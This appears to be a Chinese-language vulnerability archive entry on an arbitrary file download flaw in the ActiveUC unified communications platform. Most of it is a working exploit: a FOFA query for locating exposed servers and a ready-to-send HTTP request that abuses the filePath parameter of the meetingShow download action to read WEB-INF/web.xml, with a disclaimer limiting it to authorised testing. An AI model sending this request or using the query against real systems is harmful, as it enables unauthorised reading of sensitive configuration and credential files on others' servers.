---
title: 网动统一通信平台ActiveUC存在任意文件下载漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: ''
product: 网通统一通信平台ActiveUC
published: '2024-04-23'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-6853.html
biupoc_url: https://poc.biu.life/ti/svlHwEeDjLpv35Ct3XwQBx170iBBSnp3UIC9Ij60CCbTND51JjlmuQr2v93Vv4sexeJ3m4SXo7P12C9nVy2PqY_zRDPBJ01YqSF3_YGRSjYryYIVgzgGcVg
references:
- https://www.ddpoc.com/DVB-2024-6853.html
---

# 网动统一通信平台ActiveUC存在任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/svlHwEeDjLpv35Ct3XwQBx170iBBSnp3UIC9Ij60CCbTND51JjlmuQr2v93Vv4sexeJ3m4SXo7P12C9nVy2PqY_zRDPBJ01YqSF3_YGRSjYryYIVgzgGcVg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：网通统一通信平台ActiveUC
- **收录日期**：2024-04-23
- **PoC 状态**：Public

## 描述

网动统一通信平台meetingShow接口处存在任意文件下载漏洞，攻击者可能利用该漏洞读取服务器上的敏感文件

## PoC

```http
## 网动统一通信平台ActiveUC存在任意文件下载漏洞





## fofa

```

title="网动统一通信平台(Active UC)"

```





## poc

```javascript

GET /acenter/meetingShow!downloadDocument.action?filePath=WEB-INF/web.xml HTTP/1.1

Host: your-ip

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Accept-Encoding: gzip, deflate

Upgrade-Insecure-Requests: 1

Connection: close

```



![image-20240928185228979](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202409281852079.png)
```

独立文件：[`pocs/2024/2024_网动统一通信平台activeuc存在任意文件下载漏洞.http`](../../pocs/2024/2024_网动统一通信平台activeuc存在任意文件下载漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-6853.html
